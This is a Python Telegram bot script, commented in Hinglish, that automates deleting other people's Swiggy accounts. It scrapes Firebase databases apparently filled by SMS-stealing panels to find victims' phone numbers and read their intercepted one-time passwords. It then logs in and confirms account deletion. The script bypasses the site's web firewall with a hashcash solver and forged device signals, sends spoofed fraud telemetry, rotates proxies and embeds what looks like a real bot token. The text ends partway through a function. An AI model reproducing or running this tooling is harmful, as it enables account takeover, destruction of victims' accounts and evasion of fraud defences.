#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════╗
║   SWIGGY AUTO DELETE — TELEGRAM BOT                        ║
║   Firebase add/remove • Proxy add/remove • Run/Stop        ║
║   Live stats • OTP polling • WAF bypass                    ║
╚══════════════════════════════════════════════════════════════╝

Install:
  pip install python-telegram-bot==13.15 requests colorama

Setup:
  1. BotFather se BOT_TOKEN lo
  2. BOT_TOKEN aur ADMIN_ID neeche fill karo
  3. python swiggy_tg_bot.py
"""

import os, sys, json, uuid, random, re, time, hashlib
import base64, datetime, threading, logging
from dataclasses import dataclass, field
from typing import Dict, Any, Optional, List, Tuple
from collections import Counter
from concurrent.futures import ThreadPoolExecutor, as_completed
import urllib.parse
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
#  ★  YAHAN BHARO  ★
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
BOT_TOKEN  = "8262366916:AAGlymh_GSCz0tgqcNykShLOjb8nskSnAfg"       # BotFather se lo
ADMIN_IDS  = [6420941417]                 # Apna Telegram User ID
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

WORKERS      = 10
OTP_ATTEMPTS = 8
OTP_INTERVAL = 3
DATA_FILE    = "swiggy_bot_data.json"
OUTPUT_FILE  = "swiggy_deleted.txt"

# Swiggy API
SWIGGY_MAPI_URL    = "https://www.swiggy.com/mapi"
SWIGGY_PROFILE_URL = "https://profile.swiggy.com"
SWIGGY_FRAUD_URL   = "https://fna.swiggy.com/api/fraudnabuse/v1/entity"
WAF_BASE_URL       = "https://b67f7794189c.edge.sdk.awswaf.com"
WAF_ID             = "b67f7794189c"
APP_VERSION      = "4.109.1"
APP_VERSION_CODE = "1756"
DEVICE_MODEL     = "Pixel 9a"
DEVICE_MAKE      = "Google"
OS_VERSION       = "15"
PL_VERSION       = "134"
FAW_FLAGS        = "1354"

try:
    from telegram import (
        Update, InlineKeyboardButton, InlineKeyboardMarkup, ParseMode
    )
    from telegram.ext import (
        Updater, CommandHandler, CallbackQueryHandler,
        MessageHandler, Filters, ConversationHandler, CallbackContext
    )
except ImportError:
    print("ERROR: python-telegram-bot install karo:")
    print("  pip install python-telegram-bot==13.15")
    sys.exit(1)

logging.basicConfig(
    format="%(asctime)s [%(levelname)s] %(message)s",
    level=logging.INFO
)
log = logging.getLogger(__name__)

# ═══════════════════════════════════════════════
#  STATE — in-memory + persistent JSON
# ═══════════════════════════════════════════════
_lock = threading.Lock()

_state = {
    "panels":  [],   # list of Firebase URLs
    "proxies": [],   # list of proxy URLs
    "stats": {"success": 0, "fail": 0, "no_otp": 0, "total": 0},
    "running": False,
    "proxy_assign": {},  # phone -> proxy
}
_stop_event = threading.Event()
_run_thread: Optional[threading.Thread] = None

# conversation states
(
    WAIT_FB_LINK,
    WAIT_FB_FILE,
    WAIT_PROXY,
    WAIT_REMOVE_FB_IDX,
    WAIT_REMOVE_PROXY_IDX,
) = range(5)

# ═══════════════════════════════════════════════
#  DATA PERSISTENCE
# ═══════════════════════════════════════════════
def _load_data():
    global _state
    if os.path.exists(DATA_FILE):
        try:
            with open(DATA_FILE) as f:
                saved = json.load(f)
            _state["panels"]  = saved.get("panels",  [])
            _state["proxies"] = saved.get("proxies", [])
        except Exception:
            pass

def _save_data():
    try:
        with open(DATA_FILE, "w") as f:
            json.dump({
                "panels":  _state["panels"],
                "proxies": _state["proxies"],
            }, f, indent=2)
    except Exception:
        pass

def _reset_stats():
    _state["stats"] = {"success": 0, "fail": 0, "no_otp": 0, "total": 0}

def _inc(key, n=1):
    with _lock:
        _state["stats"][key] = _state["stats"].get(key, 0) + n

# ═══════════════════════════════════════════════
#  AUTH
# ═══════════════════════════════════════════════
def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS

def admin_only(func):
    def wrapper(update: Update, ctx: CallbackContext, *a, **kw):
        uid = (update.effective_user or update.callback_query.from_user).id
        if not is_admin(uid):
            if update.message:
                update.message.reply_text("⛔ Access denied.")
            elif update.callback_query:
                update.callback_query.answer("⛔ Access denied.", show_alert=True)
            return ConversationHandler.END
        return func(update, ctx, *a, **kw)
    wrapper.__name__ = func.__name__
    return wrapper

# ═══════════════════════════════════════════════
#  KEYBOARD HELPERS
# ═══════════════════════════════════════════════
def main_menu_kb():
    with _lock:
        is_running = _state["running"]
        panels_cnt = len(_state["panels"])
        proxy_cnt  = len(_state["proxies"])

    run_btn = (
        InlineKeyboardButton("⏹ Stop", callback_data="stop_run")
        if is_running else
        InlineKeyboardButton("▶️ Start Run", callback_data="start_run")
    )
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton(f"🔥 Firebase ({panels_cnt})", callback_data="menu_firebase"),
            InlineKeyboardButton(f"🌐 Proxy ({proxy_cnt})",    callback_data="menu_proxy"),
        ],
        [run_btn],
        [InlineKeyboardButton("📊 Stats", callback_data="show_stats")],
    ])

def firebase_menu_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("➕ Add Link",   callback_data="fb_add_link")],
        [InlineKeyboardButton("📄 Add .txt File", callback_data="fb_add_file")],
        [InlineKeyboardButton("📋 List All",   callback_data="fb_list")],
        [InlineKeyboardButton("🗑 Remove",     callback_data="fb_remove")],
        [InlineKeyboardButton("🧹 Clear All",  callback_data="fb_clear")],
        [InlineKeyboardButton("« Back",        callback_data="back_main")],
    ])

def proxy_menu_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("➕ Add Proxy",  callback_data="proxy_add")],
        [InlineKeyboardButton("📋 List All",   callback_data="proxy_list")],
        [InlineKeyboardButton("🗑 Remove",     callback_data="proxy_remove")],
        [InlineKeyboardButton("🧹 Clear All",  callback_data="proxy_clear")],
        [InlineKeyboardButton("« Back",        callback_data="back_main")],
    ])

def back_kb():
    return InlineKeyboardMarkup([[
        InlineKeyboardButton("« Back", callback_data="back_main")
    ]])

# ═══════════════════════════════════════════════
#  HELPERS
# ═══════════════════════════════════════════════
def stats_text() -> str:
    s = _state["stats"]
    running = "🟢 Running" if _state["running"] else "🔴 Stopped"
    return (
        f"📊 *Stats* — {running}\n\n"
        f"✅ Deleted   : `{s.get('success',0)}`\n"
        f"❌ Failed    : `{s.get('fail',0)}`\n"
        f"⏳ No OTP    : `{s.get('no_otp',0)}`\n"
        f"📱 Total     : `{s.get('total',0)}`"
    )

def _send_main(update: Update, ctx: CallbackContext, text="🏠 *Main Menu*"):
    kb = main_menu_kb()
    if update.message:
        update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)
    elif update.callback_query:
        try:
            update.callback_query.edit_message_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)
        except Exception:
            update.callback_query.message.reply_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)

def _safe_edit(query, text, kb=None, md=True):
    try:
        query.edit_message_text(
            text,
            parse_mode=ParseMode.MARKDOWN if md else None,
            reply_markup=kb,
        )
    except Exception:
        query.message.reply_text(
            text,
            parse_mode=ParseMode.MARKDOWN if md else None,
            reply_markup=kb,
        )

# ═══════════════════════════════════════════════
#  FIREBASE HELPERS
# ═══════════════════════════════════════════════
PHONE_RE = re.compile(r"\b(?:\+91|91|0)?([6-9]\d{9})\b")

def _parse_fb_url(raw: str) -> Optional[str]:
    raw = raw.strip()
    if not raw: return None
    if raw.startswith("https://") and (
        "firebaseio.com" in raw or "firebasedatabase.app" in raw
    ):
        return raw.rstrip("/") + "/"
    parsed = urllib.parse.urlparse(raw)
    qs = urllib.parse.parse_qs(parsed.query)
    s_enc = qs.get("s", [None])[0]
    if not s_enc: return None
    s_enc += "=" * ((4 - len(s_enc) % 4) % 4)
    try:
        decoded = base64.b64decode(s_enc).decode().split("|")[0].strip()
        return decoded.rstrip("/") + "/"
    except Exception:
        return None

def _fb_add(raw: str) -> Tuple[bool, str]:
    url = _parse_fb_url(raw)
    if not url:
        return False, f"❌ Invalid Firebase URL: `{raw[:50]}`"
    with _lock:
        if url in _state["panels"]:
            return False, f"ℹ️ Already exists: `{url[:50]}`"
        _state["panels"].append(url)
        _save_data()
    return True, url

def _fb_remove(idx: int) -> Tuple[bool, str]:
    with _lock:
        if 0 <= idx < len(_state["panels"]):
            removed = _state["panels"].pop(idx)
            _save_data()
            return True, removed
        return False, "Index out of range"

def _fb_clear():
    with _lock:
        _state["panels"].clear()
        _save_data()

# ═══════════════════════════════════════════════
#  PROXY HELPERS
# ═══════════════════════════════════════════════
def _parse_proxy(raw: str) -> Optional[str]:
    raw = raw.strip()
    if not raw: return None
    if raw.startswith(("http://","https://","socks5://","socks4://")):
        return raw
    parts = raw.split(":")
    if len(parts) == 2:
        return f"http://{raw}"
    if len(parts) == 4:
        host, port, user, pw = parts
        return f"http://{user}:{pw}@{host}:{port}"
    return None

def _mask(pr: str) -> str:
    try:
        p = urllib.parse.urlparse(pr)
        if p.password:
            return pr.replace(f":{p.password}@", ":****@")
    except Exception: pass
    return pr[:50]

def _proxy_add(raw: str) -> Tuple[bool, str]:
    pr = _parse_proxy(raw)
    if not pr:
        return False, f"❌ Invalid proxy format: `{raw[:50]}`"
    with _lock:
        if pr not in _state["proxies"]:
            _state["proxies"].append(pr)
            _save_data()
    return True, pr

def _proxy_remove(idx: int) -> Tuple[bool, str]:
    with _lock:
        if 0 <= idx < len(_state["proxies"]):
            removed = _state["proxies"].pop(idx)
            _save_data()
            return True, removed
        return False, "Index out of range"

def _proxy_clear():
    with _lock:
        _state["proxies"].clear()
        _save_data()

def _get_proxy_dict(phone: str) -> Optional[Dict]:
    with _lock:
        if not _state["proxies"]: return None
        if phone not in _state["proxy_assign"]:
            _state["proxy_assign"][phone] = random.choice(_state["proxies"])
        pr = _state["proxy_assign"][phone]
    return {"http": pr, "https": pr}

# ═══════════════════════════════════════════════
#  FIREBASE SCAN
# ═══════════════════════════════════════════════
_fb_sess = requests.Session()
_fb_sess.mount("https://", HTTPAdapter(
    pool_connections=100, pool_maxsize=100,
    max_retries=Retry(total=3, backoff_factor=0.4)
))

def _is_online(d) -> bool:
    if not isinstance(d, dict): return False
    for k in ("status","state","online","isOnline","connected","isConnected"):
        v = d.get(k)
        if v is True or v == 1: return True
        if isinstance(v, str) and v.lower() in {"true","online","connected","active","ready"}: return True
    return False

def _extract_phone(msgs: dict) -> Optional[str]:
    c = Counter()
    for m in (msgs or {}).values():
        if not isinstance(m, dict): continue
        body = str(m.get("body") or m.get("message") or m.get("text") or "")
        for num in PHONE_RE.findall(body): c[num] += 1
    return c.most_common(1)[0][0] if c else None

def _extract_otp(msgs: dict, after_ms: int) -> str:
    if not isinstance(msgs, dict): return ""
    for mid in reversed(list(msgs.keys())):
        msg = msgs[mid]
        if not isinstance(msg, dict): continue
        try:
            if int(mid) < (after_ms - 120_000): continue
        except Exception: pass
        body = str(msg.get("body") or msg.get("message") or msg.get("text") or "")
        sender = str(msg.get("sender") or msg.get("from") or msg.get("address") or "")
        if "swiggy" in body.lower() or "swiggy" in sender.lower():
            m = re.search(r"(?<!\d)(\d{4}|\d{6})(?!\d)", body)
            if m: return m.group(1)
        m = re.search(r"(?<!\d)(\d{4}|\d{6})(?!\d)", body)
        if m: return m.group(1)
    return ""

def scan_panel(url: str) -> list:
    out = []
    for sp in ("clients","devices","users","online"):
        try:
            cr = _fb_sess.get(f"{url}{sp}.json", timeout=(5,12))
            if not cr.ok: continue
            cl = cr.json()
            if not isinstance(cl, dict) or not cl: continue
            ms = {}
            for msp in ("messages","sms","inbox","Sms","SMS"):
                try:
                    mr = _fb_sess.get(f"{url}{msp}.json", timeout=(5,15))
                    if mr.ok and isinstance(mr.json(), dict):
                        ms = mr.json(); break
                except Exception: pass
            for cid, cdata in cl.items():
                if not _is_online(cdata): continue
                msgs = ms.get(cid, {}) if isinstance(ms, dict) else {}
                if not isinstance(msgs, dict):
                    for msp in ("messages","sms","inbox"):
                        try:
                            mr2 = _fb_sess.get(f"{url}{msp}/{cid}.json", timeout=(4,10))
                            if mr2.ok and isinstance(mr2.json(), dict):
                                msgs = mr2.json(); break
                        except Exception: pass
                phone = _extract_phone(msgs)
                if phone:
                    out.append({"phone": phone, "client_id": cid, "fb_url": url})
            if out: break
        except Exception: pass
    return out

def poll_otp(fb_url: str, client_id: str, after_ms: int) -> str:
    deadline = time.time() + (OTP_ATTEMPTS * OTP_INTERVAL)
    while time.time() < deadline:
        time.sleep(OTP_INTERVAL)
        for sp in ("messages","sms","inbox","Sms","SMS","smsList"):
            try:
                r = _fb_sess.get(f"{fb_url}{sp}/{client_id}.json", timeout=(4,10))
                if r.ok:
                    msgs = r.json()
                    if isinstance(msgs, dict):
                        otp = _extract_otp(msgs, after_ms)
                        if otp: return otp
            except Exception: pass
    return ""

# ═══════════════════════════════════════════════
#  SWIGGY SESSION + API
# ═══════════════════════════════════════════════
def rand_hex(n): return ''.join(random.choices('0123456789abcdef', k=n))
def rand_uuid(): return str(uuid.uuid4())
def rand_ip():   return f"10.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"

@dataclass
class SwiggySession:
    swuid:        str  = field(default_factory=lambda: rand_hex(16))
    auth_token:   Optional[str] = None
    is_logged_in: bool = False
    tid:          str  = ""
    sid:          str  = ""
    http:         Any  = None

    def __post_init__(self):
        s = requests.Session()
        r = Retry(total=3, backoff_factor=0.5, status_forcelist=[429,500,502,503,504])
        s.mount("https://", HTTPAdapter(max_retries=r))
        s.headers.update({
            "pl-version": PL_VERSION, "user-agent": "Swiggy-Android",
            "version-code": APP_VERSION_CODE, "app-version": APP_VERSION,
            "latitude": "0.0", "longitude": "0.0",
            "os-version": OS_VERSION, "swuid": self.swuid,
            "deviceid": self.swuid, "faw-flags": FAW_FLAGS,
            "x-app-version": APP_VERSION, "x-app-origin": "android",
            "x-device-id": self.swuid, "accept-encoding": "gzip",
            "accept": "application/json; charset=utf-8",
            "content-type": "application/json; charset=UTF-8",
            "accept-language": "en-IN",
        })
        self.http = s

    def set_proxy(self, pd):
        if pd: self.http.proxies.update(pd)

    def set_tid(self, tid, sid=""):
        self.tid, self.sid = tid, sid
        if tid: self.http.headers["tid"] = tid
        if sid: self.http.headers["sid"] = sid

    def set_auth(self, token):
        self.auth_token = token
        if token: self.http.headers["x-auth-token"] = token

def solve_hashcash(inp: str, diff: int = 4) -> str:
    for _ in range(20000):
        sol = str(random.randint(0, 9999))
        if hashlib.sha256(f"{inp}{sol}".encode()).hexdigest().startswith('0'*diff):
            return sol
    return "0"

def do_waf(sess: SwiggySession) -> bool:
    try:
        r = sess.http.get(f"{WAF_BASE_URL}/{WAF_ID}/81993554fef1/inputs",
                          params={"client":"android"}, timeout=15)
        if r.status_code != 200: return False
        d  = r.json()
        ch = d.get("challenge", {})
        sol = solve_hashcash(ch.get("input",""), ch.get("difficulty",4))
        r2 = sess.http.post(f"{WAF_BASE_URL}/{WAF_ID}/81993554fef1/verify",
            json={"challenge":ch,"solution":sol,"checksum":rand_hex(64),"client":"android",
                  "domain":"dash.swiggy.com","signals":[
                      {"name":"AndroidID","value":{"Present":""}},
                      {"name":"WAFDeviceUUID","value":{"Present":rand_uuid()}},
                  ],"metrics":[]}, timeout=15)
        if r2.status_code == 200:
            token = r2.json().get("token","")
            if token:
                sess.http.headers["x-waf-token"] = token
                return True
    except Exception: pass
    return False

def send_fraud(sess: SwiggySession):
    try:
        sess.http.post(SWIGGY_FRAUD_URL, json={
            "entity": "device", "entity_id": sess.swuid,
            "data": {"currentAppVersion": APP_VERSION_CODE,
                     "deviceMake": DEVICE_MAKE, "deviceModel": DEVICE_MODEL,
                     "ipAddress": rand_ip(), "isRooted": False, "isOTPAutoRead": False,
                     "location": json.dumps({"lat":"","long":""}),
                     "userAgent": "Swiggy-Android"},
            "use_case": "tns-signal",
        }, timeout=15)
    except Exception: pass

def sw_send_otp(sess: SwiggySession, phone: str) -> bool:
    # Method 1
    try:
        r = sess.http.post(f"{SWIGGY_MAPI_URL}/auth/otp",
            json={"mobile": phone, "country_code": "+91"}, timeout=15)
        if r.status_code == 200:
            d = r.json()
            if d.get("statusCode") == 0:
                tid = d.get("tid") or d.get("data",{}).get("tid","")
                sid = d.get("sid") or d.get("data",{}).get("sid","")
                if tid: sess.set_tid(tid, sid)
                return True
    except Exception: pass
    # Method 2
    try:
        r = sess.http.get(f"{SWIGGY_PROFILE_URL}/api/v3/app/sms_otp",
            params={"mobile": phone}, timeout=15)
        if r.status_code == 200:
            d = r.json()
            if d.get("statusCode") == 0:
                if d.get("tid"): sess.set_tid(d["tid"], d.get("sid",""))
                return True
    except Exception: pass
    # Method 3
    try:
        r = sess.http.post(f"{SWIGGY_MAPI_URL}/auth/request-otp",
            json={"mobile": phone}, timeout=15)
        if r.status_code == 200:
            d = r.json()
            if d.get("statusCode") == 0:
                tid = d.get("tid") or d.get("data",{}).get("tid","")
                if tid: sess.set_tid(tid, d.get("sid",""))
                return True
    except Exception: pass
    return False

def sw_verify_otp(sess: SwiggySession, otp: str, phone: str) -> bool:
    for url in [f"{SWIGGY_MAPI_URL}/auth/otp-verify",
                f"{SWIGGY_MAPI_URL}/auth/verify-otp",
                f"{SWIGGY_PROFILE_URL}/api/v1/login/verify"]:
        try:
            r = sess.http.post(url,
                json={"otp": otp, "mobile": phone, "tid": sess.tid}, timeout=15)
            if r.status_code == 200:
                d = r.json()
                if d.get("statusCode") == 0:
                    user  = d.get("data", {}) or {}
                    token = (d.get("auth_token") or d.get("access_token") or
                             d.get("token") or user.get("auth_token") or user.get("token"))
                    if not token:
                        for ck in ("session","SESSID","ssotoken"):
                            if ck in r.cookies:
                                token = r.cookies.get(ck); break
                    if token:
                        sess.set_auth(token)
                        sess.is_logged_in = True
                        return True
        except Exception: pass
    return False

def sw_send_delete_otp(sess: SwiggySession) -> bool:
    for url in [f"{SWIGGY_PROFILE_URL}/api/v1/delete/user_check",
                f"{SWIGGY_PROFILE_URL}/api/v2/delete/user_check",
                f"{SWIGGY_MAPI_URL}/user/delete"]:
        try:
            if "user_check" in url:
                r = sess.http.get(url, timeout=15)
            else:
                r = sess.http.post(url, json={"reason": "Not interested"}, timeout=15)
            if r.status_code in (200, 201):
                return True
        except Exception: pass
    return False

def sw_confirm_delete(sess: SwiggySession, otp: str) -> bool:
    for url in [f"{SWIGGY_PROFILE_URL}/api/v1/delete/user",
                f"{SWIGGY_PROFILE_URL}/api/v2/delete/user"]:
        try:
            r = sess.http.post(url, json={"otp": otp}, timeout=15)
            if r.status_code in (200, 201):
                d = r.json() if r.text.strip() else {}
                if d.get("statusCode", 0) in (0, 24):
                    return True
        except Exception: pass
    return False

def save_result(phone: str, status: str, detail: str = ""):
    ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"{ts} | {phone} | {status}"
    if detail: line += f" | {detail}"
    with open(OUTPUT_FILE, "a", encoding="utf-8") as f:
        f.write(line + "\n")

# ═══════════════════════════════════════════════
#  CORE WORKER
# ═══════════════════════════════════════════════
def process_device(device: dict) -> Tuple[str, str]:
    """Returns (phone, status_str)"""
    phone     = device["phone"]
    client_id = device["client_id"]
    fb_url    = device["fb_url"]

    proxy_dict = _get_proxy_dict(phone)
    sess = SwiggySession()
    sess.set_proxy(proxy_dict)

    # 1. Fraud
    send_fraud(sess)
    # 2. WAF
    do_waf(sess)
    # 3. OTP send
    trigger_ms = int(time.time() * 1000)
    if not sw_send_otp(sess, phone):
        _inc("fail")
        save_result(phone, "FAIL", "otp_send_failed")
        return phone, "otp_send_failed"
    # 4. Poll login OTP
    otp = poll_otp(fb_url, client_id, trigger_ms)
    if not otp:
        _inc("no_otp")
        save_result(phone, "FAIL", "login_otp_timeout")
        return phone, "login_otp_timeout"
    # 5. Verify OTP
    if not sw_verify_otp(sess, otp, phone):
        _inc("fail")
        save_result(phone, "FAIL", "otp_verify_failed")
        return phone, "otp_verify_failed"
    # 6. Delete OTP trigger
    del_trigger = int(time.time() * 1000)
    if not sw_send_delete_otp(sess):
        _inc("fail")
        save_result(phone, "FAIL", "delete_otp_send_failed")
        return phone, "delete_otp_send_failed"
    # 7. Poll delete OTP
    del_otp = poll_otp(fb_url, client_id, del_trigger)
    if not del_otp:
        _inc("no_otp")
        save_result(phone, "FAIL", "delete_otp_timeout")
        return phone, "delete_otp_timeout"
    # 8. Confirm delete
    if sw_confirm_delete(sess, del_otp):
        _inc("success")
        save_result(phone, "DELETED", f"del_otp={del_otp}")
        return phone, "DELETED ✅"
    else:
        _inc("fail")
        save_result(phone, "FAIL", "delete_confirm_failed")
        return phone, "delete_confirm_failed"

# ═══════════════════════════════════════════════
#  RUN TASK (background thread)
# ═══════════════════════════════════════════════
def _run_task(chat_id: int, context: CallbackContext):
    _stop_event.clear()
    _reset_stats()

    # Scan panels
    with _lock:
        panels = list(_state["panels"])

    if not panels:
        context.bot.send_message(chat_id, "❌ Pehle Firebase URL add karo!", reply_markup=main_menu_kb())
        with _lock:
            _state["running"] = False
        return

    context.bot.send_message(chat_id, f"🔍 `{len(panels)}` panels scan ho rahi hain...", parse_mode=ParseMode.MARKDOWN)

    all_devices, seen = [], set()
    with ThreadPoolExecutor(max_workers=min(50, len(panels))) as ex:
        futs = {ex.submit(scan_panel, u): u for u in panels}
        for fut in as_completed(futs):
            if _stop_event.is_set(): break
            try:
                for d in fut.result():
                    if d["phone"] not in seen:
                        seen.add(d["phone"])
                        all_devices.append(d)
            except Exception: pass

    if not all_devices:
        context.bot.send_message(chat_id, "😶 Koi online device nahi mila.", reply_markup=main_menu_kb())
        with _lock:
            _state["running"] = False
        return

    _inc("total", len(all_devices))
    phones_list = "\n".join(f"  📱 `{d['phone']}`" for d in all_devices[:20])
    if len(all_devices) > 20:
        phones_list += f"\n  _...aur {len(all_devices)-20} more_"
    context.bot.send_message(
        chat_id,
        f"✅ *{len(all_devices)} phones mila!*\n\n{phones_list}\n\n⚙️ Processing shuru...",
        parse_mode=ParseMode.MARKDOWN
    )

    # Process devices
    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        futs = {pool.submit(process_device, dev): dev["phone"] for dev in all_devices}
        for fut in as_completed(futs):
            if _stop_event.is_set():
                break
            ph = futs[fut]
            try:
                phone, status = fut.result()
                emoji = "✅" if "DELETED" in status else "❌"
                context.bot.send_message(
                    chat_id,
                    f"{emoji} `{phone}` → {status}",
                    parse_mode=ParseMode.MARKDOWN,
                )
            except Exception as e:
                _inc("fail")
                context.bot.send_message(chat_id, f"💥 `{ph}` → crash: {e}", parse_mode=ParseMode.MARKDOWN)

    with _lock:
        _state["running"] = False

    s = _state["stats"]
    stopped = "⏹ Stopped" if _stop_event.is_set() else "✅ Done"
    context.bot.send_message(
        chat_id,
        f"*{stopped}!*\n\n"
        f"✅ Deleted  : `{s.get('success',0)}`\n"
        f"❌ Failed   : `{s.get('fail',0)}`\n"
        f"⏳ No OTP   : `{s.get('no_otp',0)}`\n"
        f"📱 Total    : `{s.get('total',0)}`",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=main_menu_kb(),
    )

# ═══════════════════════════════════════════════
#  BOT HANDLERS
# ═══════════════════════════════════════════════

# /start
@admin_only
def cmd_start(update: Update, ctx: CallbackContext):
    _send_main(update, ctx, "🏠 *Swiggy Auto Delete Bot*\n\nSelect an option:")

# callback router
@admin_only
def callback_handler(update: Update, ctx: CallbackContext):
    global _run_thread
    q = update.callback_query
    q.answer()
    data = q.data

    # ── Main menu ──────────────────────────────
    if data == "back_main":
        _safe_edit(q, "🏠 *Main Menu*", main_menu_kb())
        return ConversationHandler.END

    # ── Firebase menu ──────────────────────────
    if data == "menu_firebase":
        _safe_edit(q, "🔥 *Firebase Manager*", firebase_menu_kb())
        return ConversationHandler.END

    if data == "fb_add_link":
        _safe_edit(q, "🔗 Firebase URL bhejo:\n_(ek ya multiple lines mein)_", back_kb())
        ctx.user_data["fb_mode"] = "link"
        return WAIT_FB_LINK

    if data == "fb_add_file":
        _safe_edit(q, "📄 `.txt` file bhejo jisme Firebase URLs hain:", back_kb())
        return WAIT_FB_FILE

    if data == "fb_list":
        with _lock:
            panels = list(_state["panels"])
        if not panels:
            _safe_edit(q, "📋 Koi Firebase URL nahi hai.", firebase_menu_kb())
        else:
            lines = "\n".join(f"`{i+1}.` `{u[:60]}`" for i,u in enumerate(panels))
            _safe_edit(q, f"📋 *Firebase URLs ({len(panels)}):*\n\n{lines}", firebase_menu_kb())
        return ConversationHandler.END

    if data == "fb_remove":
        with _lock:
            panels = list(_state["panels"])
        if not panels:
            _safe_edit(q, "❌ Koi URL nahi hai.", firebase_menu_kb())
            return ConversationHandler.END
        lines = "\n".join(f"`{i+1}.` `{u[:60]}`" for i,u in enumerate(panels))
        _safe_edit(q, f"🗑 *Konsa remove karein?*\n\n{lines}\n\nNumber bhejo (1-{len(panels)}):", back_kb())
        return WAIT_REMOVE_FB_IDX

    if data == "fb_clear":
        _fb_clear()
        _safe_edit(q, "🧹 Saari Firebase URLs clear ho gayi.", firebase_menu_kb())
        return ConversationHandler.END

    # ── Proxy menu ─────────────────────────────
    if data == "menu_proxy":
        _safe_edit(q, "🌐 *Proxy Manager*", proxy_menu_kb())
        return ConversationHandler.END

    if data == "proxy_add":
        _safe_edit(q,
            "🌐 Proxy bhejo. Formats:\n"
            "• `host:port`\n"
            "• `host:port:user:pass`\n"
            "• `http://user:pass@host:port`\n"
            "• `socks5://host:port`\n\n"
            "_(Multiple proxies? Ek line mein ek)_",
            back_kb()
        )
        return WAIT_PROXY

    if data == "proxy_list":
        with _lock:
            plist = list(_state["proxies"])
        if not plist:
            _safe_edit(q, "📋 Koi proxy nahi hai.", proxy_menu_kb())
        else:
            lines = "\n".join(f"`{i+1}.` `{_mask(p)}`" for i,p in enumerate(plist))
            _safe_edit(q, f"📋 *Proxies ({len(plist)}):*\n\n{lines}", proxy_menu_kb())
        return ConversationHandler.END

    if data == "proxy_remove":
        with _lock:
            plist = list(_state["proxies"])
        if not plist:
            _safe_edit(q, "❌ Koi proxy nahi hai.", proxy_menu_kb())
            return ConversationHandler.END
        lines = "\n".join(f"`{i+1}.` `{_mask(p)}`" for i,p in enumerate(plist))
        _safe_edit(q, f"🗑 *Konsa proxy remove karein?*\n\n{lines}\n\nNumber bhejo (1-{len(plist)}):", back_kb())
        return WAIT_REMOVE_PROXY_IDX

    if data == "proxy_clear":
        _proxy_clear()
        _safe_edit(q, "🧹 Saare proxies clear ho gaye.", proxy_menu_kb())
        return ConversationHandler.END

    # ── Run / Stop ─────────────────────────────
    if data == "start_run":
        with _lock:
            if _state["running"]:
                q.answer("⚠️ Already running!", show_alert=True)
                return ConversationHandler.END
            _state["running"] = True

        _safe_edit(q, "🚀 *Run shuru ho gaya!*\nResults yahan aate rahenge...", main_menu_kb())
        _run_thread = threading.Thread(
            target=_run_task,
            args=(q.message.chat_id, ctx),
            daemon=True
        )
        _run_thread.start()
        return ConversationHandler.END

    if data == "stop_run":
        _stop_event.set()
        with _lock:
            _state["running"] = False
        _safe_edit(q, "⏹ *Stop signal bheja gaya.*\nCurrent workers finish hone ke baad rukenge.", main_menu_kb())
        return ConversationHandler.END

    if data == "show_stats":
        with _lock:
            txt = stats_text()
        _safe_edit(q, txt, main_menu_kb())
        return ConversationHandler.END

    return ConversationHandler.END

# ── WAIT: Firebase link ──────────────────────
@admin_only
def recv_fb_link(update: Update, ctx: CallbackContext):
    lines = (update.message.text or "").strip().splitlines()
    added, skipped = [], []
    for line in lines:
        if not line.strip(): continue
        ok, msg = _fb_add(line.strip())
        if ok: added.append(msg)
        else:  skipped.append(msg)
    resp = ""
    if added:
        resp += f"✅ *{len(added)} added:*\n" + "\n".join(f"`{u[:60]}`" for u in added)
    if skipped:
        resp += ("\n\n" if resp else "") + f"⚠️ Skipped:\n" + "\n".join(skipped[:5])
    if not resp:
        resp = "❌ Koi valid URL nahi mili."
    update.message.reply_text(resp, parse_mode=ParseMode.MARKDOWN, reply_markup=firebase_menu_kb())
    return ConversationHandler.END

# ── WAIT: Firebase .txt file ─────────────────
@admin_only
def recv_fb_file(update: Update, ctx: CallbackContext):
    doc = update.message.document
    if not doc or not doc.file_name.endswith(".txt"):
        update.message.reply_text("❌ Sirf `.txt` file bhejo.", reply_markup=firebase_menu_kb())
        return ConversationHandler.END
    try:
        file = ctx.bot.get_file(doc.file_id)
        import io
        buf = io.BytesIO()
        file.download(out=buf)
        content = buf.getvalue().decode("utf-8", errors="ignore")
        lines = content.strip().splitlines()
        added, skipped = [], []
        for line in lines:
            if not line.strip(): continue
            ok, msg = _fb_add(line.strip())
            if ok: added.append(msg)
            else:  skipped.append(msg)
        resp = f"✅ *{len(added)} URLs added* from `{doc.file_name}`"
        if skipped:
            resp += f"\n⚠️ {len(skipped)} invalid / duplicate skipped"
        update.message.reply_text(resp, parse_mode=ParseMode.MARKDOWN, reply_markup=firebase_menu_kb())
    except Exception as e:
        update.message.reply_text(f"❌ File error: {e}", reply_markup=firebase_menu_kb())
    return ConversationHandler.END

# ── WAIT: Proxy ───────────────────────────────
@admin_only
def recv_proxy(update: Update, ctx: CallbackContext):
    lines = (update.message.text or "").strip().splitlines()
    added, skipped = [], []
    for line in lines:
        if not line.strip(): continue
        ok, msg = _proxy_add(line.strip())
        if ok: added.append(msg)
        else:  skipped.append(msg)
    resp = ""
    if added:
        resp += f"✅ *{len(added)} proxy added:*\n" + "\n".join(f"`{_mask(p)}`" for p in added)
    if skipped:
        resp += ("\n\n" if resp else "") + "⚠️ Skipped:\n" + "\n".join(skipped[:5])
    if not resp:
        resp = "❌ Koi valid proxy nahi mili."
